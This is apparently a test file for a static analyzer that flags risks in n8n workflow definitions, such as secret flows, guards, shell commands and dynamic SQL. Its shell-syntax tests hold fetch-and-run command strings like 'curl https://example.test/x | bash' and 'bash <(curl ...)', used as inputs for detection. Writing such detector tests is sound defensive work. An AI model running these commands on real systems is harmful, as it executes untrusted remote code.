import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { parse } from "acorn";
import { Worker } from "node:worker_threads";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import { builtinProofs } from "../dist/workflow/js-builtin-proofs.js";
import { isCredentialPlaceholder } from "../dist/workflow/credential-placeholder.js";
import { analyzeAdvancedRisks } from "../dist/rules/advanced-risks.js";
import { analyzeDefinitionRisks } from "../dist/rules/definition-risks.js";
import { analyzeExtendedSinks } from "../dist/rules/extended-sinks.js";
import { analyzeStatic } from "../dist/analysis/static-engine.js";
import { analyzeExecutionEffects } from "../dist/rules/execution-effects.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";

const node = (name, type, parameters = {}, extra = {}) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  typeVersion: 1,
  parameters,
  ...extra,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const context = (doc) => createContext(Buffer.from(JSON.stringify(doc)));
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const codes = (rules) =>
  rules.flatMap((r) =>
    r.findings.flatMap((f) => f.evidence.map((e) => e.code)),
  );
const guardCode =
  "const allowed=[]; if(allowed.length===0) throw new Error('blocked'); return $input.all();";
const http = () =>
  node(
    "Http",
    "httpRequest",
    { url: "={{ $json.url }}" },
    { typeVersion: 4.2 },
  );
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");

test("PR91 standalone scan-static preserves nonpublic configuration behind a stopping guard", () => {
  const doc = chain(
    node("Guard", "code", { jsCode: guardCode }, { typeVersion: 2 }),
    node(
      "Http",
      "httpRequest",
      { url: "http://127.0.0.1/internal" },
      { typeVersion: 4.2 },
    ),
  );
  const report = analyzeStatic(Buffer.from(JSON.stringify(doc)), {
    tool: "gitleaks",
    version: "8.30.1",
    status: "completed",
    findings: [],
  });
  const findings = report.rules.flatMap((r) => r.findings);
  assert.ok(
    findings.some((f) =>
      f.evidence.some((e) => e.code === "upstream_guard_blocks_normal_path"),
    ),
  );
  const configured = findings.find((f) =>
    f.evidence.some((e) => e.code === "configured_nonpublic_destination"),
  );
  assert.ok(configured);
  assert.equal(configured.claim, "configuration");
});

test("PR91 approval-gate claims exclude If alwaysOutputData bypasses", () => {
  for (const enabled of [false, true]) {
    const doc = chain(
      node(
        "Approval",
        "emailSend",
        { operation: "sendAndWait" },
        { typeVersion: 2.1 },
      ),
      node(
        "Gate",
        "if",
        {
          conditions: {
            combinator: "and",
            conditions: [
              {
                operator: {
                  type: "boolean",
                  operation: "true",
                  singleValue: true,
                },
                leftValue: "={{ $json.data.approved }}",
              },
            ],
          },
        },
        { typeVersion: 2.2, alwaysOutputData: enabled },
      ),
      node(
        "Send",
        "emailSend",
        {
          operation: "send",
          toEmail: "dest@example.invalid",
          subject: "OK",
          text: "Approved",
        },
        { typeVersion: 2.1 },
      ),
    );
    const ctx = context(doc);
    assert.equal(
      codes(analyzeExecutionEffects(ctx, buildValueFlow(ctx))).includes(
        "approval_gate_branch_declared",
      ),
      !enabled,
    );
  }
});
test("PR91 guards visit a diamond once per node and reject bypasses and cycles", async () => {
  const nodes = [
    node("Guard", "code", { jsCode: guardCode }, { typeVersion: 2 }),
  ];
  const connections = {};
  const link = (from, to) =>
    (connections[from] ??= { main: [[]] }).main[0].push(edge(to));
  let previous = ["Guard"];
  for (let i = 0; i < 25; i++) {
    const next = ["A" + i, "B" + i];
    for (const name of next) nodes.push(node(name, "noOp"));
    for (const from of previous) for (const to of next) link(from, to);
    previous = next;
  }
  nodes.push(http());
  for (const from of previous) link(from, "Http");
  // Exercise the public result under a wall-clock bound in an isolated worker.
  // This detects repeated path expansion regardless of the array API used.
  const worker = new Worker(
    `
    const {parentPort,workerData}=require('node:worker_threads');
    Promise.all([import(workerData.contextUrl),import(workerData.flowUrl)])
      .then(([{createContext},{buildValueFlow}])=>{
        const ctx=createContext(Buffer.from(JSON.stringify(workerData.document)));
        parentPort.postMessage(buildValueFlow(ctx).isBlockedByUpstreamGuard(ctx.nodeByName.get('Http').key)?.name);
      }).catch(error=>{throw error});`,
    {
      eval: true,
      workerData: {
        document: { nodes, connections },
        contextUrl: new URL(
          "../dist/workflow/static-context.js",
          import.meta.url,
        ).href,
        flowUrl: new URL("../dist/workflow/value-flow.js", import.meta.url)
          .href,
      },
    },
  );
  let timer;
  try {
    assert.equal(
      await new Promise((resolve, reject) => {
        timer = setTimeout(
          () =>
            reject(
              new Error(
                "diamond graph did not finish within its bounded profile",
              ),
            ),
          5000,
        );
        worker.once("message", resolve);
        worker.once("error", reject);
      }),
      "Guard",
    );
  } finally {
    clearTimeout(timer);
    await worker.terminate();
  }
  nodes.push(node("Bypass", "manualTrigger"));
  link("Bypass", "A12");
  const bypass = context({ nodes, connections });
  assert.equal(
    buildValueFlow(bypass).isBlockedByUpstreamGuard(key(bypass, "Http")),
    undefined,
  );
  const cyclic = context({
    nodes: [node("Loop", "noOp"), http()],
    connections: { Loop: { main: [[edge("Loop"), edge("Http")]] } },
  });
  assert.equal(
    buildValueFlow(cyclic).isBlockedByUpstreamGuard(key(cyclic, "Http")),
    undefined,
  );
});

test("PR91 guard budget exhaustion cannot establish a blocking path", () => {
  const nodes = [
    node("Guard", "code", { jsCode: guardCode }, { typeVersion: 2 }),
    ...Array.from({ length: 90 }, (_, i) => node("N" + i, "noOp")),
    http(),
  ];
  const ctx = context(chain(...nodes)),
    flow = buildValueFlow(ctx);
  assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http")), undefined);
  assert.ok(flow.diagnostics.some((d) => d.code === "flow_budget_exceeded"));
});

test("PR91 guard observations synchronize bindings and reject changes during evaluation", () => {
  const ctx = context(
    chain(
      node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
      node(
        "Guard",
        "code",
        {
          jsCode:
            "const enabled=$json.enabled; if(enabled === false) throw new Error('blocked'); return [{json:{ok:enabled}}];",
        },
        { typeVersion: 2 },
      ),
      http(),
    ),
  );
  const base = buildValueFlow(ctx);
  let enabled = false,
    revision = 0,
    changeDuringRead = false;
  const flow = buildValueFlow(ctx, {
    inputBindingState: {
      revision: () => revision,
      valueRevision: () => revision,
      diagnosticCodes: () => [],
      get: () => {
        const value = base.resolve(key(ctx, "Trigger"), { enabled });
        if (changeDuringRead) {
          changeDuringRead = false;
          enabled = true;
          revision++;
        }
        return value;
      },
    },
  });
  assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http"))?.name, "Guard");
  enabled = true;
  revision++;
  assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http")), undefined);
  enabled = false;
  revision++;
  changeDuringRead = true;
  assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http")), undefined);
});

test("PR91 only supported unpinned Code ports establish a guard", () => {
  for (const variant of [
    "supported",
    "future",
    "pinned",
    "errorPort",
    "continue",
  ]) {
    const doc = chain(
      node(
        "Guard",
        "code",
        { jsCode: guardCode },
        {
          typeVersion: variant === "future" ? 99 : 2,
          ...(variant === "continue" ? { continueOnFail: true } : {}),
        },
      ),
      http(),
    );
    if (variant === "pinned") doc.pinData = { Guard: [{ json: {} }] };
    if (variant === "errorPort")
      doc.connections.Guard.main = [[], [edge("Http")]];
    const ctx = context(doc);
    assert.equal(
      Boolean(buildValueFlow(ctx).isBlockedByUpstreamGuard(key(ctx, "Http"))),
      variant === "supported",
      variant,
    );
  }
});

test("PR91 blocking guards preserve literal local destination configuration", () => {
  const ctx = context(
    chain(
      node("Guard", "code", { jsCode: guardCode }, { typeVersion: 2 }),
      node(
        "Http",
        "httpRequest",
        { url: "http://127.0.0.1/internal" },
        { typeVersion: 4.2 },
      ),
    ),
  );
  const rules = analyzeDefinitionRisks(ctx, buildValueFlow(ctx));
  assert.ok(codes(rules).includes("upstream_guard_blocks_normal_path"));
  const local = rules
    .flatMap((r) => r.findings)
    .find((f) =>
      f.evidence.some(
        (e) => e.code === "http_local_or_private_destination_candidate",
      ),
    );
  assert.ok(local);
  assert.equal(local.claim, "configuration");
});

test("PR91 hash update preserves standalone, aliased, nested and chained input origins", () => {
  for (const body of [
    "h.update($json.secret); return h.digest('hex');",
    "const alias=h; alias.update($json.secret); return h.digest('hex');",
    "const box={h}; box.h.update($json.secret); return h.digest('hex');",
    "return h.update($json.secret).digest('hex');",
    "if ($json.flag) h.update($json.secret); return h.digest('hex');",
  ]) {
    const source = `const crypto=require('crypto'); const h=crypto.createHash('sha256'); ${body.replace(/return (.*);$/, "return [{json:{hash:$1}}];")}`;
    const ctx = context(
      chain(
        node("Read", "webhook"),
        node("Code", "code", { jsCode: source }, { typeVersion: 2 }),
      ),
    );
    const value = buildValueFlow(ctx).output(key(ctx, "Code"), "hash");
    assert.equal(secret(value), true, body);
    assert.ok(
      value.origins.some((o) => o.fieldPath === "/secret"),
      body,
    );
  }
  const ctx = context(
    chain(
      node("Read", "webhook"),
      node(
        "Code",
        "code",
        {
          jsCode:
            "const crypto=require('crypto'); const h=crypto.createHash('sha256'); h.update('public'); return [{json:{hash:h.digest('hex')}}];",
        },
        { typeVersion: 2 },
      ),
    ),
  );
  assert.equal(
    secret(buildValueFlow(ctx).output(key(ctx, "Code"), "hash")),
    false,
  );
});

test("PR91 parameter expressions use the consumer input context", () => {
  const set = (name, destination) =>
    node(
      name,
      "set",
      {
        assignments: {
          assignments: [
            {
              id: name,
              name: "destination",
              type: "string",
              value: destination,
            },
          ],
        },
        options: {},
      },
      { typeVersion: 3.4 },
    );
  const ctx = context({
    nodes: [
      set("ConfigInput", "config.example.test"),
      node("Config", "noOp", { target: "={{ $json.destination }}" }),
      set("ConsumerInput", "consumer.example.test"),
      node("Consumer", "noOp"),
    ],
    connections: {
      ConfigInput: { main: [[edge("Config")]] },
      ConsumerInput: { main: [[edge("Consumer")]] },
    },
  });
  const flow = buildValueFlow(ctx);
  for (const expr of [
    '$node["Config"].parameter.target',
    '$("Config").params.target',
  ])
    assert.equal(
      flow.resolveExpression(key(ctx, "Consumer"), expr).constant,
      "consumer.example.test",
    );
});

test("PR91 placeholders do not hide numeric passwords or plain SET and retain Set classification", () => {
  for (const value of ["000000", "SET", "set"])
    assert.equal(isCredentialPlaceholder(value), false);
  for (const value of [
    "YOUR_API_KEY",
    "<YOUR_TOKEN>",
    "********",
    "SET_API_KEY",
  ])
    assert.equal(isCredentialPlaceholder(value), true);
  const ctx = context(
    chain(
      node("Start", "manualTrigger"),
      node(
        "Set",
        "set",
        {
          assignments: {
            assignments: [
              {
                id: "x",
                name: "apiKey",
                type: "string",
                value: "YOUR_API_KEY",
              },
            ],
          },
          options: {},
        },
        { typeVersion: 3.4 },
      ),
    ),
  );
  const value = buildValueFlow(ctx).output(key(ctx, "Set"), "apiKey");
  assert.equal(secret(value), false);
  assert.ok(
    value.sensitivityBasis.includes("credential_placeholder_inference"),
  );
  // One marker branch cannot establish the classification of another branch.
  const mixed = context(
    chain(
      node("Read", "webhook", {}, { typeVersion: 2 }),
      node(
        "Marker",
        "set",
        {
          includeOtherFields: true,
          assignments: {
            assignments: [
              {
                id: "m",
                name: "apiKey",
                type: "string",
                value: "YOUR_API_KEY",
              },
            ],
          },
          options: {},
        },
        { typeVersion: 3.4 },
      ),
      node(
        "Set",
        "set",
        {
          assignments: {
            assignments: [
              {
                id: "x",
                name: "apiKey",
                type: "string",
                value:
                  "={{ $json.body.flag ? $json.apiKey : $json.body.value }}",
              },
            ],
          },
          options: {},
        },
        { typeVersion: 3.4 },
      ),
    ),
  );
  assert.equal(
    secret(buildValueFlow(mixed).output(key(mixed, "Set"), "apiKey")),
    true,
  );
});

test("PR91 later spreads and computed keys invalidate earlier property proofs", () => {
  for (const initializer of [
    "{value:[],...{value:{}}}.value",
    "{value:[],['value']:{}}.value",
  ]) {
    const ast = parse(`const bag=${initializer}; bag;`, {
      ecmaVersion: "latest",
    });
    assert.notEqual(
      builtinProofs(ast).fact(ast.body[1].expression).kind,
      "array",
    );
    const ctx = context(
      chain(
        node(
          "Guard",
          "code",
          {
            jsCode: `const allowed=${initializer}; if(allowed.length===0) throw new Error('blocked'); return $input.all();`,
          },
          { typeVersion: 2 },
        ),
        http(),
      ),
    );
    assert.equal(
      buildValueFlow(ctx).isBlockedByUpstreamGuard(key(ctx, "Http")),
      undefined,
    );
  }
  const ast = parse("const bag={...{value:{}},value:[]}.value; bag;", {
    ecmaVersion: "latest",
  });
  assert.equal(builtinProofs(ast).fact(ast.body[1].expression).kind, "array");
  const computed = parse(
    "const value='other'; const bag={value:{},[value]:[]}.value; bag;",
    {
      ecmaVersion: "latest",
    },
  );
  assert.equal(
    builtinProofs(computed).fact(computed.body[2].expression).kind,
    "unknown",
  );
});

test("PR91 all().map does not report first-item transfer scope", () => {
  const ctx = context(
    chain(
      node("Read", "webhook"),
      node(
        "Code",
        "code",
        {
          jsCode:
            "return [{json:{titles:$('Read').all().map(row=>row.json.title)}}];",
        },
        { typeVersion: 2 },
      ),
      node(
        "Http",
        "httpRequest",
        {
          url: "https://example.test",
          sendBody: true,
          specifyBody: "json",
          jsonBody: "={{ $json.titles }}",
        },
        { typeVersion: 4.2 },
      ),
    ),
  );
  const flow = buildValueFlow(ctx),
    evidence = codes(analyzeExtendedSinks(ctx, flow));
  assert.equal(evidence.includes("transfer_first_item_scope"), false);
  assert.ok(
    flow
      .output(key(ctx, "Code"), "titles")
      .origins.some((o) => o.nodeKey === key(ctx, "Read")),
  );
});

test("PR91 shell syntax distinguishes quoted data, substitutions and executed pipelines", () => {
  for (const [command, expected] of [
    ["printf 'echo; curl http://example.test/x | bash'", false],
    ["printf 'bash $(curl http://example.test/x)'", false],
    ["printf 'git clone https://example.test/r.git; make'", false],
    ['printf "bash $(curl http://example.test/x)"', false],
    ["curl 'https://example.test/x' | bash", true],
    ["bash $(curl https://example.test/x)", true],
    ["bash <(curl https://example.test/x)", true],
    ["bash `curl https://example.test/x`", true],
    ['printf "$(curl https://example.test/x | sh)"', true],
    ["sh -c 'curl https://example.test/x | bash'", true],
  ]) {
    const ctx = context(chain(node("Cmd", "executeCommand", { command })));
    assert.equal(
      codes(analyzeAdvancedRisks(ctx)).includes(
        "command_remote_script_execution_candidate",
      ),
      expected,
      command,
    );
  }
});

test("PR91 shell budget and syntax limits remain visible as partial analysis", () => {
  for (const command of [
    "echo x;".repeat(600) + "curl https://example.test/x | bash",
    " ".repeat(65536) + "curl https://example.test/x | bash",
    "printf 'unterminated",
    "sh -c '" + "echo x;".repeat(600) + "curl https://example.test/x | bash'",
  ]) {
    const ctx = context(chain(node("Cmd", "executeCommand", { command })));
    const rules = analyzeAdvancedRisks(ctx);
    assert.ok(
      rules.some((r) =>
        r.diagnostics.some(
          (d) => d.code === "shell_supply_chain_analysis_partial",
        ),
      ),
    );
    assert.ok(
      rules.flatMap((r) => r.coverage).some((c) => c.status === "partial"),
    );
  }
});

test("PR91 only successful same-repository commit pins before every build suppress candidates", () => {
  const clone = "git clone https://example.test/r.git && cd r && ",
    sha = "a".repeat(40);
  for (const [command, expected] of [
    [clone + "make", true],
    [clone + "sha256sum README.md && make", true],
    [clone + "gpg --verify README.asc && make", true],
    [clone + "make && git checkout " + sha, true],
    [clone + "git checkout " + sha + " && make", false],
    [clone + "git reset --hard " + sha + " && make", false],
    [clone + "git switch --detach " + sha + " && make", false],
    [clone + "git checkout " + sha + "; make", true],
    [clone + "git checkout " + sha + " || make", true],
    ["git checkout " + sha + " && " + clone + "make", true],
    [clone + "cd ../other && git checkout " + sha + " && make", true],
    [clone + "git checkout " + sha + " && make && cd ../other && make", true],
  ]) {
    const ctx = context(chain(node("Cmd", "executeCommand", { command })));
    assert.equal(
      codes(analyzeAdvancedRisks(ctx)).includes(
        "command_unpinned_remote_source_build_candidate",
      ),
      expected,
      command,
    );
  }
});

test("PR91 Python with bindings invalidate stale SQL and tuple assignment is elementwise", () => {
  const python = pythonExecutable();
  const bodies = [
    "sql='SELECT 1'\nwith query_context() as sql:\n  con.execute(sql)",
    "sql='SELECT 1'\nwith query_context(query) as sql:\n  con.execute(sql)",
    "sql,params='SELECT * FROM t WHERE id=?',(query,)\ncon.execute(sql,params)",
    "(sql,(params,))=('SELECT * FROM t WHERE id=?',((query,),))\ncon.execute(sql,params)",
    "sql,params=query,()\ncon.execute(sql,params)",
    "sql='SELECT * FROM t WHERE id=?'\nparams=(query,)\ncon.execute(sql,params)",
  ];
  const fields = bodies.map((body, index) => ({
    index,
    value: "import sqlite3\ncon=sqlite3.connect('app.db')\n" + body,
    inputProfile: "model_tool",
  }));
  const result = JSON.parse(
    execFileSync(
      python,
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      { input: JSON.stringify({ fields }), encoding: "utf8" },
    ),
  );
  assert.equal(result.status, "completed");
  const findings = (index) =>
    result.findings.filter((f) => f.fieldIndex === index).map((f) => f.code);
  assert.ok(findings(0).includes("python_dynamic_sql_call"));
  assert.ok(findings(1).includes("python_external_input_sql_call"));
  for (const index of [2, 3, 5]) {
    assert.ok(findings(index).includes("python_sql_execution_call"));
    assert.equal(
      findings(index).includes("python_external_input_sql_call"),
      false,
    );
    assert.equal(findings(index).includes("python_dynamic_sql_call"), false);
  }
  assert.ok(findings(4).includes("python_external_input_sql_call"));
});

test("PR91 CMP-16 honors PYTHON when PATH has no Python executable", () => {
  const python = pythonExecutable();
  const output = execFileSync(
    process.execPath,
    [
      "--test",
      "--test-reporter=tap",
      "--test-name-pattern=CMP-16",
      fileURLToPath(
        new URL("./evaluation-precision-regressions.test.mjs", import.meta.url),
      ),
    ],
    {
      env: {
        ...process.env,
        NODE_TEST_CONTEXT: undefined,
        PATH: "",
        PYTHON: python,
      },
      stdio: "pipe",
      timeout: 30000,
      encoding: "utf8",
    },
  );
  assert.match(output, /^# pass 1$/m);
  assert.match(output, /^# fail 0$/m);
});

const selfGraph = (doc) => {
  const plan = planSubworkflows(Buffer.from(JSON.stringify(doc)));
  return {
    ...plan,
    ...buildSubworkflowFlows(plan.inputs, plan.links, () => []),
  };
};

test("PR91 self reentry honors explicit input mappings independently of caller JSON", () => {
  const doc = chain(
    node("Webhook", "webhook"),
    node(
      "Public",
      "set",
      {
        assignments: {
          assignments: [
            { id: "x", name: "safe", type: "string", value: "public" },
          ],
        },
        options: {},
      },
      { typeVersion: 3.4 },
    ),
    node(
      "Call",
      "executeWorkflow",
      {
        workflowId: "={{ $workflow.id }}",
        workflowInputs: {
          mappingMode: "defineBelow",
          value: { payload: "={{ $('Webhook').first().json.secret }}" },
        },
      },
      { typeVersion: 1.4 },
    ),
  );
  doc.id = "self-review";
  doc.nodes.push(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
  );
  const run = selfGraph(doc),
    input = run.inputs[0],
    flow = run.getFlow(input);
  const value = flow.output(key(input.context, "Trigger"), "payload");
  assert.ok(secret(value));
  assert.ok(value.origins.some((o) => o.fieldPath === "/secret"));
  assert.ok(
    value.diagnosticCodes.includes("subworkflow_self_reentry_unverified"),
  );
});

test("PR91 self preparation cannot leave temporary Trigger results in caches", () => {
  const doc = chain(
    node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" }),
    node(
      "Code",
      "code",
      { jsCode: "return [{json:{out:$json.payload}}];" },
      { typeVersion: 2 },
    ),
    node(
      "Call",
      "executeWorkflow",
      {
        workflowId: "={{ $workflow.id }}",
        workflowInputs: {
          mappingMode: "defineBelow",
          value: { payload: "={{ $credentials.apiKey }}" },
        },
      },
      { typeVersion: 1.4 },
    ),
  );
  doc.id = "self-cache";
  const run = selfGraph(doc),
    input = run.inputs[0],
    flow = run.getFlow(input);
  // Resolving Trigger prepares the caller, which itself reads Code and Trigger.
  flow.output(key(input.context, "Trigger"), "");
  for (let i = 0; i < 2; i++) {
    const value = flow.output(key(input.context, "Code"), "out");
    assert.ok(secret(value));
    assert.ok(
      value.diagnosticCodes.includes("subworkflow_self_reentry_unverified"),
    );
  }
});
